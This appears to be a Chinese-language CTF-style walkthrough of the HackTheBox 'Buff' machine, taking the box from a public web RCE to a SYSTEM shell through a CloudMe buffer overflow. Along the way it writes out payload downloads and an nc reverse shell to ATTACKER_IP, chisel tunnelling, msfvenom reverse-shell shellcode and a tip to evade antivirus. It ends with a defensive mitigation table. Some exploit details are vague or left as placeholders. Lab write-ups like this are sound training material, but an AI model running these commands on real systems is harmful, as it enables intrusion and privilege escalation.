---
title: HackTheBox Buff 靶机完整渗透测试复现
description: 从信息收集、Gym Management Software 1.0 RCE 获取 Webshell、nc 反弹 Shell、winPEAS
  信息收集、CloudMe 本地服务端口转发利用提权至管理员的全链路实战复现
category: program-analysis
tags:
- HackTheBox
- Buff
- 渗透测试
- RCE
- Gym Management Software
- Webshell
- Netcat
- winPEAS
- CloudMe
- 端口转发
- chisel
- 提权
- Windows
- 实战复现
date: 2024-01-15
updated: '2026-11-18'
---

## 概述

本页面记录 HackTheBox **Buff** 靶机的完整渗透测试复现流程，覆盖从外网信息收集、Web 应用漏洞利用获取初始立足点、反弹交互式 Shell、主机枚举与漏洞挖掘、本地服务端口转发、本地提权漏洞利用至 SYSTEM 权限的全攻击链。适合作为渗透测试实战教学、OSCP 风格靶机复现参考及红队基础技能训练素材。

## 攻击链全景

```mermaid
graph LR
    A[信息收集 nmap] --> B[发现 7680/8080 端口]
    B --> C[识别 Gym Management Software 1.0]
    C --> D[搜索公开 Exp RCE]
    D --> E[获取 Webshell]
    E --> F[上传 nc.exe 反弹 CMD Shell]
    F --> G[上传 winPEAS 枚举]
    G --> H[发现 CloudMe 127.0.0.1:8888]
    H --> I[使用 chisel 端口转发]
    I --> J[本地利用 CloudMe 漏洞]
    J --> K[获取 SYSTEM 权限 Shell]
    K --> L[读取 Root Flag]
```

## 信息收集

### 端口扫描与服务识别

使用 `nmap` 全端口快速扫描并对开放端口做版本探测：

```bash
ports=$(nmap -p- --min-rate=1000 -T4 10.10.10.128 | grep '^[0-9]' | cut -d '/' -f 1 | tr '\n' ',' | sed 's/,$//')
nmap -sC -sV -p$ports 10.10.10.128
```

**扫描结果**：
- **7680/tcp**  —  pando-pub / Web 管理界面
- **8080/tcp**  —  http / Jetty 9.4.z-SNAPSHOT

> 💡 两端口均为 Web 服务，后续聚焦 8080 端口的 Gym Management Software。

### Web 应用指纹识别

访问 `http://10.10.10.128:8080` 发现页面底部标注 **"Made using Gym Management Software 1.0"**，结合搜索引擎快速定位对应公开漏洞利用代码。

## 漏洞利用：Gym Management Software 1.0 RCE

### 公开 Exp 复现

GitHub / Exploit-DB 搜索到该版本存在**未授权远程代码执行**（CVE 编号待补充），直接运行公开 Exp 即可落地 Webshell。

```bash
python3 exploit.py http://10.10.10.128:8080
```

成功返回可交互的 Webshell 接口（通常为 PHP / JSP / ASPX 单行木马）。

### 升级为交互式 CMD Shell

Webshell 受限于无 TTY、命令回显不便，需上传 **nc.exe (Windows 版含 `-e` 参数)** 反弹原生 `cmd.exe`。

**文件传输链路**：
1. 攻击机：`python3 -m http.server 8000` 托管 `nc.exe`
2. 目标机：`certutil -urlcache -split -f http://ATTACKER_IP:8000/nc.exe nc.exe` 或 `powershell -c "Invoke-WebRequest -OutFile nc.exe http://ATTACKER_IP:8000/nc.exe"`
3. 目标机执行反弹：
   ```cmd
   nc.exe -e cmd.exe ATTACKER_IP 4444
   ```
4. 攻击机监听：`rlwrap nc -lvnp 4444`

> 🔗 相关工具链：[[port-forwarding-penetration-testing]]、[[frp内网渗透应用]]、[[pystinger-socks4-proxy-webshell-pivoting]]

### 获取用户 Flag

```cmd
type C:\Users\shaun\Desktop\user.txt
```

## 后渗透枚举：winPEAS 自动化收集

上传 **winPEAS.exe**（建议使用混淆版本规避 AV）并执行：

```cmd
certutil -urlcache -split -f http://ATTACKER_IP:8000/winPEAS.exe winPEAS.exe
winPEAS.exe > pe.txt 2>&1
```

**关键发现**：
- **CloudMe** 进程以 `SYSTEM` 权限运行，监听 **127.0.0.1:8888**（本地回环，防火墙默认不放行外网）
- 该版本 CloudMe 存在**缓冲区溢出 / 栈溢出**漏洞（CVE-2018-6892 或类似），可实现本地提权

> 🔗 详细枚举方法论：[[xd-security-privilege-escalation-notes-day58-64]]、[[info-gathering-tools-collection]]

## 端口转发：突破本地服务访问限制

CloudMe 仅绑定 `127.0.0.1:8888`，需将攻击机流量转发至目标机该端口。选用 **chisel**（TCP/UDP 隧道，单二进制、跨平台、支持反向隧道）。

### chisel 原理速览

| 角色 | 命令 | 说明 |
|------|------|------|
| **Server (攻击机)** | `./chisel server -p 9999 --reverse` | 监听 9999，接受客户端反向连接并开启远程端口映射 |
| **Client (目标机)** | `./chisel client ATTACKER_IP:9999 R:8888:127.0.0.1:8888` | 将目标机 127.0.0.1:8888 映射到攻击机本地 8888 端口 |

> 🔗 替代方案对比：[[http-proxy-tunneling-goproxy-netsh]]（goproxy + netsh）、[[internal-network-pivoting-techniques]]（FRP / SOCKS / SMB Beacon）、[[cobalt-strike-external-c2-smb-beacon]]（SMB Beacon + External C2）

### 实战步骤

1. 攻击机下载对应架构 `chisel` 并启动 Server
2. 目标机上传 `chisel.exe` 并执行 Client 命令
3. 验证：攻击机 `nc -zv 127.0.0.1 8888` 连通

## 本地提权：CloudMe 漏洞利用

### 漏洞背景

CloudMe ≤ 1.11.2 存在**栈缓冲区溢出**，攻击者向 8888 端口发送超长 Payload 可控制 EIP，配合 `JMP ESP` / ROP 链执行 Shellcode。

### Exp 适配与 Payload 生成

使用 `msfvenom` 生成 **反向 Meterpreter / 反向 CMD** Shellcode，注入公开 Exp 模板：

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER_IP LPORT=5555 -f python -v shellcode
```

将输出的 `shellcode` 变量替换进 Python Exp（参考 Exploit-DB 44470 或同类 PoC）。

### 触发漏洞获取 SYSTEM Shell

```bash
python3 cloudme_exploit.py 127.0.0.1 8888
```

攻击机监听 `5555` 端口即可接收 **NT AUTHORITY\SYSTEM** 权限的交互式 Shell。

### 获取 Root Flag

```cmd
type C:\Users\Administrator\Desktop\root.txt
```

## 关键工具与资源清单

| 类别 | 工具 / 资源 | 获取链接 |
|------|-------------|----------|
| Netcat (Windows `-e`) | `nc.exe` | https://github.com/int0x33/nc.exe/blob/master/nc.exe |
| 主机枚举 | `winPEAS.exe` (Obfuscated Release) | https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS/winPEASexe/winPEAS/bin/Obfuscated%20Releases |
| CloudMe Exp 参考 | Exploit-DB 44470 | https://www.exploit-db.com/exploits/44470 |
| 端口转发 | `chisel` | https://github.com/jpillora/chisel |
| Payload 生成 | `msfvenom` (Metasploit Framework) | 内置 Kali / 自行安装 |

## 复盘与防御视角

| 阶段 | 攻击面 | 检测 / 缓解建议 |
|------|--------|-----------------|
| **Web RCE** | 组件使用已知漏洞版本 | 组件库版本管理、WAF 规则覆盖、定期漏洞扫描 [[sqlmap-comprehensive-guide]] |
| **Webshell 落地** | 可写目录、脚本执行权限 | 目录权限最小化、禁用危险函数、文件完整性监控 (FIM) |
| **反弹 Shell** | 出站连接不受限 | 防火墙/EDR 拦截异常进程网络连接、应用层允许列表 |
| **本地枚举** | winPEAS 等工具执行 | 应用控制 (AppLocker/WDAC)、行为审计、蜜罐进程 |
| **本地服务暴露** | CloudMe 绑定 127.0.0.1 但高权限运行 | 最小权限运行服务、补丁管理、端口绑定审计 |
| **端口转发利用** | chisel 等隧道工具双向通信 | 流量基线分析、异常隧道特征检测、零信任网络分段 |
| **本地提权** | 未修补内核/第三方软件漏洞 | 自动化补丁部署、内核加固 (KPTI/CET)、EDR 内存保护 |

> 🔗 红队 OPSEC 视角：[[redteam-hw-opsec-guidelines]]、[[memory-scanning-tools-evasion-techniques]]、[[cobalt-strike-ssl-keystore-evasion]]

## 交叉引用与延伸阅读

- **同类靶机复现**：[[vulnhub-doubletrouble-writeup]]（Shellshock + Dirty COW）、[[vulnhub-admx-new-writeup]]（WordPress + MySQL UDF）、[[vulnhub-platform-resource-index]]（750+ 镜像索引）
- **内网穿透与代理技术栈**：[[frp内网渗透应用]]、[[port-forwarding-penetration-testing]]、[[pystinger-socks4-proxy-webshell-pivoting]]、[[http-proxy-tunneling-goproxy-netsh]]、[[internal-network-pivoting-techniques]]
- **Windows 提权体系**：[[xd-security-privilege-escalation-notes-day58-64]]、[[windows-scheduled-task-persistence-techniques]]、[[ppl-injection-createprocess-bof-fix]]、[[windows-token-nerfing-pplguard-trusted-labels]]
- **C2 基础设施隐匿**：[[c2-redirectors-malleable-c2-profiles]]、[[cobalt-strike-external-c2-smb-beacon]]、[[cobalt-strike-ssl-keystore-evasion]]
- **漏洞利用开发基础**：[[rop-linux-x86-beginner-tutorial]]、[[stack-overflow-fundamentals-tutorial]]、[[heap-overflow-principles-unlink-exploitation]]、[[shellcode-analysis-techniques]]

## 结语

Buff 靶机虽定位为 **Easy** 难度，但其攻击链完整覆盖了 **Web RCE → 交互式 Shell 升级 → 自动化枚举 → 本地服务发现 → 端口转发突破 → 本地提权** 六大核心环节，是练习「从外网到内网、从低权到高权」标准流程的优质教具。建议学习者在复现基础上，尝试：
1. 手工编写 Gym Management Software RCE Exp（而非直接使用公开脚本）
2. 替换 chisel 为 FRP / nps / iox 等隧道工具对比稳定性
3. 分析 CloudMe 漏洞根因并尝试绕过 DEP/ASLR/CFG 等缓解措施
4. 结合 [[cobalt-strike-4.7-bof-internals]] 将提权阶段改为 BOF 无文件落地执行

---

> **页面维护提示**：若发现工具链接失效、CVE 编号更新或新增缓解措施，请及时修订本页面并同步更新交叉引用。

## 来源

- [3072-201906-202301_17](../sources/3072-201906-202301_17.md)
